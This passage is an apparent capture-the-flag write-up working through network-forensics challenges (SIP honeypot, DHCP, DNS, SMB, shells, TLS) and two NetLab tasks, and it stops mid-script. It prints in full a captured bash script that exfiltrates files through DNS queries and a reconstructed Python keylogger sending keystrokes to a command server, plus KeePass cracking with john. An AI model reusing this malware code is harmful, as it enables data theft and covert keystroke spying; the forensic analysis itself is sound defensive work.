After some OSINT efforts, I know that this tool  is an open-source tool provided by `https://www.enablesecurity.com/sipvicious/`

![Q2](/Acoustic/Q2.png)

**Question 3: What is the User-Agent of the victim system?**

By checking the SIP Call stream, we can check for the User-Agent of the victim.

![User-Agent](/Acoustic/user-agent.png)

![Q3](/Acoustic/Q3.png)

**Question 4: Which tool was only used against the following extensions: 100,101,102,103, and 111?**

After reading the public repository from SipVicious, I can conclude that they use `svcrack.py` for bruteforcing SIP credentials: `https://github.com/EnableSecurity/sipvicious/blob/master/sipvicious/svcrack.py`

![Q4](/Acoustic/Q4.png)

**Question 5: Which extension on the honeypot does NOT require authentication?**

So I went on checking any frame that contains the word `friendly-scanner`. And this is what I found.

![friendly-scan](/Acoustic/scanner.png)

So it can be seen that the `100` extension if is sent will just be responsed with status `OK` even though the user may not have registered.

![Q5](/Acoustic/Q5.png)

**Question 6: How many extensions were scanned in total?**

So the idea is to grep all the lines with pattern `REGISTER sip:` and exclude the only two lines that has invalid (according to the problem) header: `REGISTER sip:honey.pot.IP.removed SIP/2.0` and `REGISTER sip:honey.pot.IP.removed;transport=UDP SIP/2.0`.

```bash
$ grep "REGISTER sip:" log.txt | grep -v "sip:honey.pot.IP.removed" > te
$ wc te
  2652   7956 124488 te
```
![Q6](/Acoustic/Q6.png)

**Question 7: There is a trace for a real SIP client. What is the corresponding user-agent? (two words, once space in between)**

So by checking the `log.txt` file, scrolling to the end. We can see there is a `User-Agent` that is not `friendly-scanner`.

```note
REGISTER sip:honey.pot.IP.removed;transport=UDP SIP/2.0
Via: SIP/2.0/UDP 89.42.194.X:47357;branch=z9hG4bK-d8754z-7a6f7243a2dcf680-1---d8754z-
Max-Forwards: 70
Contact: <sip:100@89.42.194.X:47357;rinstance=40ab3fc74606e4e6;transport=UDP>
To: "Unknown"<sip:100@honey.pot.IP.removed;transport=UDP>
From: "Unknown"<sip:100@honey.pot.IP.removed;transport=UDP>;tag=X_removed
Call-ID: NDZlYTcyYzQwYWVkYTg5NTAyMjZiNGE2ZjBiY2ZiOTA.
CSeq: 1 REGISTER
Expires: 3600
Allow: INVITE, ACK, CANCEL, BYE, NOTIFY, REFER, MESSAGE, OPTIONS, INFO, SUBSCRIBE
User-Agent: Zoiper rev.6751
Allow-Events: presence
Content-Length: 0
```

![Q7](/Acoustic/Q7.png)

**Question 8: Multiple real-world phone numbers were dialed. What was the most recent 11-digit number dialed from extension 101?**

So there multiple SIP message types, but the one that is used to start a call is `INVITE`. Based on that idea, we will check for the header `INVITE` from the extension `101`.
```note
INVITE sip:00112524021XXXX@honey.pot.IP.removed;transport=UDP SIP/2.0
Via: SIP/2.0/UDP 89.42.194.X:47357;branch=z9hG4bK-d8754z-68f9184b4bda688f-1---d8754z-
Max-Forwards: 70
Contact: <sip:100@89.42.194.X:47357;transport=UDP>
To: <sip:00112524021XXXX@honey.pot.IP.removed;transport=UDP>
From: "Unknown"<sip:100@honey.pot.IP.removed;transport=UDP>;tag=X_removed
Call-ID: ZGVlNmY2N2M0MDg5YzFjNTY3YTMzMDliOWI4YzZiNzI.
CSeq: 1 INVITE
Allow: INVITE, ACK, CANCEL, BYE, NOTIFY, REFER, MESSAGE, OPTIONS, INFO, SUBSCRIBE
Content-Type: application/sdp
User-Agent: Zoiper rev.6751
Content-Length: 330
```
So this is the pattern of the `INVITE` log. Now create a command that satisfied what we have discussed before.
```bash
$ grep -B 1 'From: "Unk
nown"<sip:101' log.txt | awk '!seen[$0]++'
To: "Unknown"<sip:101@honey.pot.IP.removed;transport=UDP>
From: "Unknown"<sip:101@honey.pot.IP.removed;transport=UDP>;tag=X_removed
--
To: <sip:900114382089XXXX@honey.pot.IP.removed;transport=UDP>
To: <sip:00112322228XXXX@honey.pot.IP.removed;transport=UDP>
To: <sip:00112524021XXXX@honey.pot.IP.removed;transport=UDP>
```
So the answer is `00112524021`.

![Q8](/Acoustic/Q8.png)

**Question 9: What are the default credentials used in the attempted basic authentication? (format is username:password)**

So to solve this, we need to understand a bit behind how `SIP Authentication` works.

SIP does not have a "login page." Instead, it uses a mechanism borrowed from HTTP called Challenge-Response:

- Request: The user sends a request (like `REGISTER` or `INVITE`).
- Challenge: The server then response with `401` status code showing that they dont know who is talking to them.
- Response: The user then send the same request, but this time, they include a header called
`Authorization`.
So the idea now is to check whether any `HTTP` packet contain `auth`.
![auth](/Acoustic/auth.png)

The data is encoded. Lets decode it.

```bash
$ echo "bWFpbnQ6cGFzc3dvcmQ=" | base64 -d
maint:password
```

We got the answer.

![Q9](/Acoustic/Q9.png)

**Question 10: Which codec does the RTP stream use? (3 words, 2 spaces in between)**

Checking the packet details in `RTP` packets.

![codec](/Acoustic/codec.png)

The answer is `ITU-T G.711 PCMU (0)`

![Q10](/Acoustic/Q10.png)

**Question 11: How long is the sampling time (in milliseconds)?**

This question is pure mathematics and OSINT. I know that the standard sampling rate for G.711 is 8000 Hz.

So the sampling time is: $$\frac{1}{8000} \approx 0.000125 \text{ s} = 0.125 \text{ ms}$$

![Q11](/Acoustic/Q11.png)

**Question 12: What was the password for the account with username 555?**

I used the second hint and I found that in the `HTTP` packet transferred, there is the password we need.

![pass](/Acoustic/httppass.png)

![Q12](/Acoustic/Q12.png)

**Question 13: Which RTP packet header field can be used to reorder out of sync RTP packets in the correct sequence?**

After some OSINT efforts, I learnt these knowledge:

There is a specific field in the RTP header used to reorder out-of-sync packets, that is the Sequence Number. It is a 16-bit field. The sequence increase by 1 for each RTP packet sent. So this can be to restore the original packet order and to detect if any packets were missed during transmission. Also, the Timestamps tend to be used for synchronization rather than packet ordering. ([Perkins 2003, p. 56](https://books.google.com.vn/books?id=OM7YJAy9_m8C&redir_esc=y))

But CyberDefenders said that answer is the `timestamp`:DDD

![Q13](/Acoustic/Q13.png)

Thats weird, maybe there was a mistake or those two number can be used for packet ordering.

**Question 14: The trace includes a secret hidden message. Can you hear it?**

I used a feature in Wireshark to listen to audio.

![me](/Acoustic/mexico.png)

That was kinda hard to hear as the audio corrupted while the answer was being transfered.

![Q14](/Acoustic/Q14.png)

## WireDive
### Scenario
WireDive is a combo traffic analysis exercise that contains various traces to help you understand how different protocols look on the wire where you can evaluate your DFIR skills against an artifact you usually encounter in today's case investigations as a security blue team member.
Challenge Files:
- dhcp.pcapng
- dns.pcapng
- https.pcapng 
- network.pcapng 
- secret_sauce.txt 
- shell.pcapng 
- smb.pcapng
### Solve
As the scenario stated, we are given 7 files to answer 35 questions.
```bash
$ ls
dhcp.pcapng  dns.pcapng  https.pcapng  network.pcapng  secret_sauce.txt  shell.pcapng  smb.pcapng
```
#### dhcp.pcapng
**Question 1: What IP address is requested by the client?**

Checking the `ARP` protocol to find the IP that the client `192.168.2.5` asked for.

![ask](/WireDive/dhcp/arp.png)

Based on common sense, I think it should be `192.168.2.244`.

![Q1](/WireDive/dhcp/Q1.png)

**Question 2: What is the transaction ID for the DHCP release?**

Checking the packets using `DHCP`.

![dhcp](/WireDive/dhcp/dhcp.png)

There is only one packet that has the `Release` type we need.

![Q2](/WireDive/dhcp/Q2.png)

**Question 3: What is the MAC address of the client?**

In the same packet as the previous question, we can find in the packet details for the MAC Address of the client.

![mac](/WireDive/dhcp/mac.png)

![Q3](/WireDive/dhcp/Q3.png)

#### dns.pcapng

**Querstion 4: What is the response for the lookup for flag.fruitinc.xyz?**

This file is small, so just by looking at it, I can easily navigate to the target packet and indentify the asnwer section in packet details.

![first](/WireDive/dns/fdns.png)

![Q4](/WireDive/dns/Q4.png)

**Question 5: Which root server responds to the google.com query? Hostname.**

Checking the packet 3 and 4, these two contain the query and reponse involving the `google.com` host.

![e](/WireDive/dns/eroot.png)

After some OSINT efforts, I know that the IP that response to the query `192.203.230.10` is universally assigned to `E-root`.

![Q5](/WireDive/dns/Q5.png)

#### smb.pcapng

**Question 6: What is the path of the file that is opened?**

I followed the stream that contain a packet that has the info related to responsing the request of opening a file.

![open](/WireDive/smb/hel.png)

That is `HelloWorld\TradeSecrets.txt`.

![Q6](/WireDive/smb/Q6.png)

**Question 7: What was the hex status code when the user SAMBA\jtomato logs in?**

Focus on the `SMB2` protocol and search for `SAMBA\jtomato`, we can see that following packet of the packet we found contain the login status where we can find the required status code.

![ns](/WireDive/smb/ntsta.png)

![Q7](/WireDive/smb/Q7.png)

**Question 8: What is the tree that is being browsed?**

After login, the user is browsing the `public` tree.

![public](/WireDive/smb/pub.png)

![Q8](/WireDive/smb/Q8.png)

**Question 9: What is the flag in the file?**

I guess the question is mentioning the `TradeSecrets.txt` file we found earlier. Lets extract it and cat for the flag.

```bash
$ cat %5cHelloWorld%5cTradeSecrets.txt | grep flag
[...] flag<OneSuperDuperSecret> [...]
```
![Q9](/WireDive/smb/Q9.png)

#### shell.pcapng
Looking at those packets that used `TCP`, I see there is a conversation between `4444` and `52242`. I think these are shell's packets indicate that it is listening on either `4444` and `52242` as shell tend to communicate over some TCP ports.

![shell1](/WireDive/shell/shell1_port.png)

The answer has 4 chars, that should be `4444`.

![Q10](/WireDive/shell/Q10.png)

**Question 11: What is the port for the second shell?**

Using the same idea as the question 10, I checked for some others `TCP` stream and found one that looks match what I found in the previous quest.

![sgell2](/WireDive/shell/shell2.png)

![Q11](/WireDive/shell/Q11.png)

**Question 12: What version of netcat is installed?**

Following the tcp stream related to the first shell, we can see that they are download netcat package.

![nc](/WireDive/shell/ncver.png)

![Q12](/WireDive/shell/Q12.png)

**Question 13: What file is added to the second shell**

In the same stream as the question 12, we can see that the first shell is open a listening port to send `\etc\passwd` over the network (aka the second shell).

![folder](/WireDive/shell/etc_pass.png)

![Q13](/WireDive/shell/Q13.png)

**Question 14: What password is used to elevate the shell?**

The command echo the password then followed by the `sudo` command.

![ele](/WireDive/shell/shell_ele.png)

![Q14](/WireDive/shell/Q14.png)

**Question 15: What is the codename of the target system's OS version?**

Still in the tcp stream 0, we can see in the line that contains `Get:` has the code name of the Ubuntu.

![codename](/WireDive/shell/codename.png)

![Q15](/WireDive/shell/Q15.png)

**Question 16: How many users are on the target system?**

Checking the TCP stream related to the second shell, we just need to count the number of users.

![user](/WireDive/shell/s2_user.png)

![Q16](/WireDive/shell/Q16.png)

#### network.pcapng

**Question 17: What is the IPv6 NTP server IP?**

Checking the `NTP` protocol (duplicate the word protocol:DDDD), I see two IPv6 Addresses. Based on the answer format, we got the answer.

![ntpserver](/WireDive/network/ntpipv6.png)

![Q17](/WireDive/network/Q17.png)

**Question 18: What is the first IP address that is requested by the DHCP client?**

Checking the `DHCP Request` packet, and check for the requested IP.

![dhcp](/WireDive/network/request.png)

![Q18](/WireDive/network/Q18.png)

**Question 19: What is the first authoritative name server returned for the domain that is being queried?**

Focusing on the `DNS` protocol (as Authorative name server are DNS server that store the source of information for a domain).

![dns_auth](/WireDive/network/dns_auth.png)

There are two name, one is `ns1`, the other is `ns2`. Lets check both of them.

![Q19](/WireDive/network/Q19.png)

**Question 20: What is the number of the first VLAN to have a topology change occur?**

To answer this question, I have found some information about VLAN, STP and BDPU. So basically, when a port of a switch is turned on, the switch check the running congif to see to whom does the port belongs to (for example `VLAN 10`). At this moment, the `STP` of that specific `VLAN` is turned on. A TCN BDPU packet is created, notifiying to the switch that the `VLAN` is on for local commnication. Based on that idea, we will be using this filter `stp.flags.tc == 1`. 

![stp_change](/WireDive/network/stp_change.png)

Checking the timestamps, we can see that the first to change is the `VLAN 20`.

![Q20](/WireDive/network/Q20.png)

**Question 21: What is the port for CDP for CCNP-LAB-S2?**

I checked for the string `CCNP-LAB-S2` and found the answer (that sounds kinda luckey:D).

![port4cdp](/WireDive/network/ccnp-lab-s2.png)

![Q21](/WireDive/network/Q21.png)

**Question 22: What is the MAC address for the root bridge for VLAN 60?**

Focus on the `VLAN 60`.

![vlan60](/WireDive/network/vlan60.png)

Here, we can easily found the root MAX address.

![Q22](/WireDive/network/Q22.png)

**Question 23: What is the IOS version running on CCNP-LAB-S2?**

Focusing on the packet that contain the string `CCNP-LAB-S2`, checking the details in the packet.

![ios](/WireDive/network/iosver.png)

![Q23](/WireDive/network/Q23.png)

**Question 24: What is the virtual IP address used for HSRP group 121?**

Filtering the packet based on the requirements of the problem. We can easily grab the answer.

![v_ip](/WireDive/network/v_ip_121.png)

![Q24](/WireDive/network/Q24.png)

**Question 25: How many router solicitations were sent?**

In IPv6 network, the ID code for RS is 133, so we just need to apply the filter `icmpv6.type == 133` and count the number of packets.

![rs](/WireDive/network/rs.png)

![Q25](/WireDive/network/Q25.png)

**Question 26: What is the management address of CCNP-LAB-S2?**

Checking the packet details  and grab the answer:D.

![mana_add](/WireDive/network/mana_add.png)

![Q26](/WireDive/network/Q26.png)

**Question 27: What is the interface being reported on in the first SNMP query?**

Focus on the `SNMP` and we can get the answer by looking at the packet details.

![snmp](/WireDive/network/snmp.png)

![Q27](/WireDive/network/Q27.png)

**Question 28: When was the NVRAM config last updated?**

I filtered for the string `NVRAM` and I followed the stream.

![nvram](/WireDive/network/nvram.png)

![Q28](/WireDive/network/Q28.png)

**Question 29: What is the IPv6 of the RADIUS server?**

In the same stream as the previous question, I found the IPv6 of the server.

![ipv6](/WireDive/network/radius.png)

![Q29](/WireDive/network/Q29.png)

#### https.pcapng

**Question 30: What has been added to web interaction with web01.fruitinc.xyz?**

I used `secret_sauce.txt` to decrypt `TLS` packets. I then search for the string in the problem and follow the `TLS` stream.

![tls](/WireDive/https/add.png)

![Q30](/WireDive/https/Q30.png)

**Question 31: What is the name of the photo that is viewed in slack?**

I think Slack may use HTTP GET to download the image from their server for the client to view it. So I check for any frame that contain the word "slack" and check for the request method == GET.

![get](/WireDive/https/slack.png)

![Q31](/WireDive/https/Q31.png)

**Question 32: What is the username and password to login to 192.168.2.1?**

I check for the word `password` in the packet details and kinda bruteforce when checking the TCP stream.

![sign](/WireDive/https/signin.png)

![Q32](/WireDive/https/Q32.png)

**Question 33: What is the certStatus for the certificate with a serial number of 07752cebe5222fcf5c7d2038984c5198?**

What a good question.

![good](/WireDive/https/good.png)

![Q33](/WireDive/https/Q33.png)

**Question 34: What is the email of someone who needs to change their password?**

In this file, I know that it invlolved the Slack app and to find who change, I apply a the filter to find any packets that contain the word `password` in the packet bytes. Then I checked for the stream manually until I found the target data.

![pass](/WireDive/https/passchange.png)

![Q34](/WireDive/https/Q34.png)

**Question 35: A service is assigned to an interface. What is the interface, and what is the service?**

I used all three hints for this question and I focused on the packet 1108, and packet 1113. I found these information in the `HTTP2` stream.

![lan](/WireDive/https/lan.png)

![ntp](/WireDive/https/ntp.png)

So the answer should be `lan:ntp`.

![Q35](/WireDive/https/Q35.png)

## NetLab1: Sharing

A protocol that looks a bit strange. Do you know how to deal with it?
### Solve
We are given a `.pcap` file.

![Q1_pcap](/Viblo_img/N1_pcap.png)

At first glance, I noticed that there are some files being transfer through the network using SMB2 protocol. So I go a head and extract those files.

```bash
[bash_shell extract]$ ls
netlab1.7z  password.txt
[bash_shell extract]$ file *
netlab1.7z:   7-zip archive data, version 0.4
password.txt: ASCII text, with no line terminators
[bash_shell extract]$ cat password.txt 
SMBprotocol
```
I got a `.7z` compressed file with encrypted data and a password file that seems to be the key for the `.7z` file. So I go a head extracting the conpressed file.

```bash
[bash_shell extract]$ 7z x netlab1.7z
[...]
Extracting archive: netlab1.7z
--
Path = netlab1.7z
Type = 7z
Physical Size = 202098
Headers Size = 162
Method = LZMA2:20 7zAES
[...]    
Enter password:SMBprotocol 

Everything is Ok
[bash_shell extract]$ ls
netlab1.7z  netlab1.db  password.txt
```
I received a `.db` file. Lets check it.

![A db file](/Viblo_img/N1_db.png)

There our flag table, lets cat it.

![Flag_N1](/Viblo_img/N1_flag.png)

We got our flag.

```
Flag{NetLab1_N0w_y0u_kn0w_SMB??} =
```

## NetLab 2: Protected Vault
### Description
We received a letter threatening that our data has been compromised and if we do not pay the ransom, all will be made public. We wonder how he managed to get it even though we protected it carefully.
### Solve
We are given a pcap file. I opened the file and immediately noticed that they are transfering the `update.sh` file through the network using `HTTP`. So I extracted that file and cat it.

![pcap_file](/Viblo_img/pcap_N2.png)

```bash
[bash_shell NetLab2: Protected Vault]$ cat update.sh
for f in $(ls .); do
    s=4
    b=50
    c=0
    
    for r in $(
        for i in $(gzip -c $f | base64 -w0 | sed "s/.\{$b\}/&\n/g"); do
            if [[ "$c" -lt "$s" ]]; then
                echo -ne "$i-."
                c=$(($c+1))
            else
                echo -ne "\n$i-."
                c=1
            fi
        done
    ); do
        dig +tries=1 +timeout=1 +noidnin +noidnout @10.2.32.72 \
            `echo -ne $r$(echo $f | base58) | tr "+" "}" | tr "/" "{"` \
            +short
    done
done
```

This script exfiltrates files through DNS queries. It starts with `for f in $(ls .); do` to iterate through all files in the current directory, then sets parameters `s=4` (chunks per batch), `b=50` (characters per chunk), and `c=0` (counter). For each file, it compresses and encodes the content with `gzip -c $f | base64 -w0`, splits it into 50-character chunks using `sed "s/.\{$b\}/&\n/g"`, and groups them into batches of 4 by checking `if [[ "$c" -lt "$s" ]]` to append either `$i-.` or `\n$i-.` with newline. Each batch is then sent as a DNS query using `dig +tries=1 +timeout=1 +noidnin +noidnout @10.2.32.72` to the target DNS server, where the subdomain is constructed by `echo -ne $r$(echo $f | base58)` (chunk + base58-encoded filename) and made DNS-compatible with `tr "+" "}" | tr "/" "{"` to replace problematic characters, effectively tunneling file data through DNS lookups.

Now we understand the bash file, we can exfiltrate the data we need.

```bash
[bash_shell NetLab2: Protected Vault]$ tshark -r netlab2.pcap -Y "dns && ip.dst == 10.2.32.72" -T fields -e dns.qry.name > queries.txt
```

And a script to decode the data.

```python
import base64
import gzip
import io

def restore_files(query_file):
    file_streams = {}
    
    with open(query_file, 'r') as f:
        lines = f.readlines()
    
    for line in lines:
        line = line.strip()
        if not line or "-." not in line:
            continue
            
        parts = line.split("-.")
        signature = parts[-1]
        chunks = parts[:-1]
        
        if signature not in file_streams:
            file_streams[signature] = []
        file_streams[signature].extend(chunks)
    
    for sig, chunks in file_streams.items():
        full_payload = "".join(chunks)
        decoded_str = full_payload.replace("}", "+").replace("{", "/")
        
        compressed_data = base64.b64decode(decoded_str)
        
        with gzip.GzipFile(fileobj=io.BytesIO(compressed_data)) as gz:
            content = gz.read()
            out_name = f"okbb_{sig}"
            
            with open(out_name, "wb") as f_out:
                f_out.write(content)

if __name__ == "__main__":
    restore_files("queries.txt")
```

There are many trash files extracted alongside with the important one, for example, this one :)??:

![gay?](/Viblo_img/gay.png)

Deckquantam. Lets continue checking the one we need, a `.kdbx` file.

```bash
[bash_shell NetLab2: Protected Vault]$ file pass.kdbx 
pass.kdbx: Keepass password database 2.x KDBX
```

I tried opening it, but it is protected.

![pass](/Viblo_img/locked.png)

I attempted cracking the password using `rockyou.txt`.

```bash
[bash_shell NetLab2: Protected Vault]$ keepass2john pass.kdbx > flag.hash
[bash_shell NetLab2: Protected Vault]$ john --wordlist=/home/datle/Documents/Wordlists/rockyou.txt flag.hash
Warning: detected hash type "KeePass", but the string is also recognized as "KeePass-opencl"
Use the "--format=KeePass-opencl" option to force loading these as that type instead
Using default input encoding: UTF-8
[...]
iloveyou         (pass)
[...]
Session completed
```
We found the password `iloveyou`. Lets check the file.

![flag_N2](/Viblo_img/flag_N2.png)

We got our flag.

```
Flag{NetLab2_DNS_3xf1ltr4t10n_15_5t3al7hy}
```

## NetLab 6: Key Capture
### Description
Bob wants to download a game, but he accidentally downloads a malicious file. Let's see what happened.
### Solve
We are given a `.pcap` file. After some quick glance, I noticed that Bob was surfind the web and downloading some stuff via `HTTP`. Lets extract it.

![Bob_download](/Viblo_img/Bob_down.png)

I received a `configure` file and some Google certificate authority. The `configure` file is what we need, while the other `gts1c3` file can be ignored.

```bash
[bash_shell ex]$ ls
 configure    'gts1c3(14)'  'gts1c3(3)'   
 gts1c3       'gts1c3(15)'  'gts1c3(6)'   success.txt
'gts1c3(10)'  'gts1c3(17)'  'gts1c3(7)'   success.txt%3fipv4
'gts1c3(11)'  'gts1c3(18)'  'gts1c3(8)'
'gts1c3(12)'  'gts1c3(20)'  'gts1c3(9)'
'gts1c3(13)'  'gts1c3(21)'
```
Quickly checked the `configure`, I noticed that it is an ELF file. Time to do some reverse game ha. 

```cmd
[bash_shell ex]$ file configure 
configure: ELF 64-bit LSB executable, x86-64, version 1 (SYSV), dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2, BuildID[sha1]=3f71fafa6e2e915b9bed491dd97e1bab785158de, for GNU/Linux 2.6.32, stripped
```
Quickly checked this file, I know that it is packed by Pyinstaller.

```bash
[bash_shell ex]$ readelf -S configure
[...]
  [26] pydata            PROGBITS         0000000000000000  0000c2f8
[...]
```

So, I will use a PyInstaller Extractor to dive deeper.

```bash
[bash_shell pyinstxtractor]$ python pyinstxtractor.py configure 
[+] Processing configure
[+] Pyinstaller version: 2.1+
[+] Python version: 3.8
[+] Length of package: 7696608 bytes
[+] Found 83 files in CArchive
[+] Beginning extraction...please standby
[+] Possible entry point: pyiboot01_bootstrap.pyc
[+] Possible entry point: pyi_rth_subprocess.pyc
[+] Possible entry point: pyi_rth_inspect.pyc
[+] Possible entry point: pyi_rth_pkgutil.pyc
[+] Possible entry point: pyi_rth_multiprocessing.pyc
[+] Possible entry point: configure.pyc
```

Here I found the `configure.pyc` - the main stuff to focus, lets disassemble it.

```bash
[bash_shell configure_extracted]$ pydisasm configure.pyc > dis.txt
```
The `dis.txt` file now can be given to Gemini to get the original py code.

```python
from pynput.keyboard import Listener
import socket
from Crypto.Util.number import bytes_to_long, long_to_bytes
import base64

class Keylogger:
    # Extracted from constants in the bytecode
    IP_ADDRESS = "10.2.32.72"
    PORT = 45093

    def __init__(self):
        self.log = ""
        # Standard socket setup: IPv4, TCP
        self.socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)

    def on_press(self, key):
        # If Enter is pressed, flush the logs to the server
        if str(key) == "Key.enter":
            print("Sending log report...")
            self.send_report()
        # If it's a standard character (e.g., 'a'), strip quotes and add space
        elif len(str(key)) == 3:
            self.log += str(key)[1] + " "
        # Otherwise just append the key representation
        else:
            self.log += str(key) + " "

    def send_report(self):
        # 1. Send the bit-length of the log data to the server
        # logic: log -> bytes -> long -> binary string -> length - 2 (remove '0b')
        self.socket.send(str(len(bin(bytes_to_long(self.log.encode()))) - 2).encode())

        # 2. Receive an encryption KEY from the server
        # logic: receive -> base64 decode -> string decode -> int
        # Buffer size is 9192
        key = int(base64.b64decode(self.socket.recv(9192)).decode())

        # 3. Encrypt the log using XOR
        # logic: log -> bytes -> long -> XOR with received KEY -> back to bytes
        self.log = long_to_bytes(bytes_to_long(self.log.encode()) ^ key)

        # 4. Send the encrypted log
        self.socket.send(self.log)

        # 5. Reset the log buffer
        self.log = ""

    def start(self):
        # Connect to the C2 server
        self.socket.connect((self.IP_ADDRESS, self.PORT))
        # Start the keyboard listener
        with Listener(on_press=self.on_press) as listener:
            listener.join()

if __name__ == "__main__":
    keylogger = Keylogger()
    keylogger.start()
```
So reading this code, I know that this works as the following flow:
- The malware tries to connect to `10.2.32.72` on port `45093`, this is the C2 server.
- The malware then capture every keystroke that the user type and send it the C2 with the encryption logic:
    - First, the client tells the server how large the data is.
    - The server responds with a dynamic Key (encoded in Base64).
    - The client XORs the log data with that Key and sends it back.

Knowing the rule, I then filtered the `.pcap` file to just focus on the IP `10.2.32.72` and port `45093`, and separated all the received packet to a new small size `.pcap` file.

![Small pcap](/Viblo_img/N6_exfi_pcap.png)

This is the script I used to exploit the the log file embedded within the new `.pcap` file.

```python
import base64
from scapy.all import rdpcap, Raw, TCP
from Crypto.Util.number import long_to_bytes, bytes_to_long

PCAP_FILE = "exfil.pcap"
def decrypt_data(encrypted_bytes, key_int):
    try:
        if not encrypted_bytes:
            return b""
        cipher_int = bytes_to_long(encrypted_bytes)
        decrypted_int = cipher_int ^ key_int
        return long_to_bytes(decrypted_int)
    except:
        return b""
def main():
    packets = rdpcap(PCAP_FILE)
    pairs = []
    current_key = None
    client_buffer = b""
    for pkt in packets:
        if TCP in pkt and Raw in pkt:
            payload = pkt[Raw].load
            
            # Check if it's a key
            is_key = False
            try:
                decoded_str = base64.b64decode(payload).decode().strip()
                if decoded_str.isdigit():
                    new_key = int(decoded_str)
                    if new_key > 1000:
                        is_key = True
                        if current_key is not None and client_buffer:
                            pairs.append({'key': current_key, 'data': client_buffer})
                        current_key = new_key
                        client_buffer = b""
            except:
                pass
            # If not a key, accumulate data
            if not is_key:
                if payload.isdigit() and len(payload) < 20:
                    continue
                if current_key is not None:
                    client_buffer += payload
    # Save last transaction
    if current_key is not None and client_buffer:
        pairs.append({'key': current_key, 'data': client_buffer})

    for i, pair in enumerate(pairs, 1):
        result = decrypt_data(pair['data'], pair['key'])
        print(result)
if __name__ == "__main__":
    main()
```
Output

```cmd
b'g o o l e . Key.backspace Key.backspace Key.backspace g l e . c o m '
b'g a i Key.space x i n h Key.space 2 k '
b'c d Key.space / '
b'l s '
b'c d Key.space Key.shift D o c u m e n t '
b'c d Key.space Key.shift D o c u m e n t s '
b'c d Key.space Key.shift ~ / Key.shift D o c u m e n t s '
b'l s '
b'r m Key.space Key.shift * '
b'!\x8c\x1d\x0f\x93\xcaA\x8dnb[a$j\xcd\x86\xb7\x9d\r%n\xd8\x7f\x1cXI\x9cc\xed\x0f\x9b\xe7\x94\x13/\xceV\xbd+(U\xa6y\xac-K\xd9\x19\x1au\x92\xa1\xa0\xa6x:\xc5{\xd3R\xf9\x8f\x93\xc4\xe2-\xd8\xd5\x153\xfb\x02_\x0b\xb82\xdd{\x08j\x18\xcd\xd0\xac\x08\x8f \xc3\x15\xb7\xc5N\x1e\x9b\xc7\xbeI\x85\xa6\xc4=9q\x13#\x1a\x0b\x84\'}\x80\xbe\x82\xc1\x02\xd3\xc6\'\xafsn\xa4UW;\x02b\x17\x02\xfa\xb9\xe2\x0f\x9f\xf0<\x9cn\x06\xa9\x08I\xb4H\x14\xff%\xe1\xfb\xda\xa1\x82\xdb\xe9d\x9d\xf9U\x99r\xdd$\xc7\x9cjy\xa4$pl\x8c\xc2\xd0\x99QL\xad#\xbaJiC\x14\xa9R\xe5\xa7\x85~=\xcf\xbe\x1e7S\xd6\xe2G\x80\x86\x05\xb2\xfb\xcdv|\xc3\x8dgOm\xb5\x05[*\x8a)\x9bXU\xc3"#gk\xafjze\xba\x88\xa7\x8f\xfd\xf3!\xb2\xd6\x9f\r<<N\xaa\'\xf1\x18J\xd6\xf2\xb3\x06C\x8b|\x0b\x9f\x02\xec]\x86RK\xcf\xcf\xe0:\xc0bT!_!bhK\x08(\xf2\x03\xe7\xd5\xcbT\x12\x84H\xf4\xca\x11\xc57\x04\xbf\xea\xbe\xc6*\xb2\x00;\xbe\xb9\x1a\x84\xb9\x05R\xf6o<\x92\xc7]\xe9N\xb1\x8d\xa6z\xd8\xf3G\xf1z\xbc`\xa7HP\xd1i1+\x8b\xd4\x94\xe2\x90\xea:\xb4\x10Q\x7f\xc2\x1c\xea\xb5\x84K\xcbG\x82DB\xbc\xdc)\xb5\xa6R\xa8\xb6|\x18\xcbE\xffq\x00\x9b \xd7\xb8\xfe\x95~\x01DH*0\xe7?\xc3\xe7\x8a\x89\x19\xc3>U/\x95\xdd\xa1\x9c\xad\xe1\x8c;\xebH$\xe9\xc9E;\xdd\xd5\x08\xb4\x07\xbbp\xce\xf8\xf4\xec\xc3\x92K\x0b\x90\x93<\r)\xe0b\xca\xbb\xeb\xf6W[p\xdfP\xad\xeb\xdf\xa6E\x11d<wkn\xfc\x8an\xf0\xf0&GV\xb0\xf6\xff)(\x06WX\xd5\x17\xb6\xc2*2\xd4\xb3n,\xed,\xd4\x04\xd24\xd3I\xe1O\xf6+\x88\xf29Q\x05^\n\x02\xac\xd4\x90\xbe\x86)\xc8\xdb\x95\xd8\x89mu?\xceP(\xa4\xbaE\xb3\x96RKC\xb8,\xd0\x91D\xa4\x0c<DfV\xba\x8b\xd3.shift > Key.space f l a g . t x t '
```
Based on the output, I could recover most of the log.

```bash
google.com
gai xinh 2k
cd /
ls
cd Document
cd Documents
cd ~/Documents
ls
rm *
[something] > flag.txt
```
That [something] should be the flag we need to find. So I went on checking the pcap file one more time, and I found that the key to XOR the last data is separated into two consecutive packets.

![conse](/Viblo_img/N6_consec_pac.png)

I concatenated the two key manually, and used this script to decode the last log - the flag.

```python
from Crypto.Util.number import long_to_bytes, bytes_to_long

key = 3416420428324225505351715513908612584542394352980149925264743807507582457902128635921803335244006909105538722895292960553899634679254128790384340258816772720983535897596967572596365504927148987886517223821666405508295571307551694604633564655998686555502129092203831908898477144247699590515203750975181617278462705820658933807051214948653422571439896700991805529546836266534116695826311579148504533882017696986326301929671545878782661918734999366372033285777551958297449231634915822338653875887157922582196819790354563968335132529128544882839052558129948001654532725951209836975182176918148357636647426533571366745866651806130742333660867387549939872633673542285132312013740514614148256031338814196948962456843619330476535975009917652076980815919528430419974510635674973670444503450756271764501754432287036778706891686197695262761063270077067539765037353934892820348466334402968629826610922999010424831935688718786700204831758589362645859586989373995885307368436863512296025450868817271221307055536181978566722437107882990795011925043766477702234639010569595501891092808393333553504482254691811588151808417491945587766677651259755284872060968177929924671696359517259687356945969368369023668157787863313742064293035762402462609798556965037579217709357504702872896643975498913347020352518004823367883627116205317383505412227805159450614976444577805322281349627838621117572808268
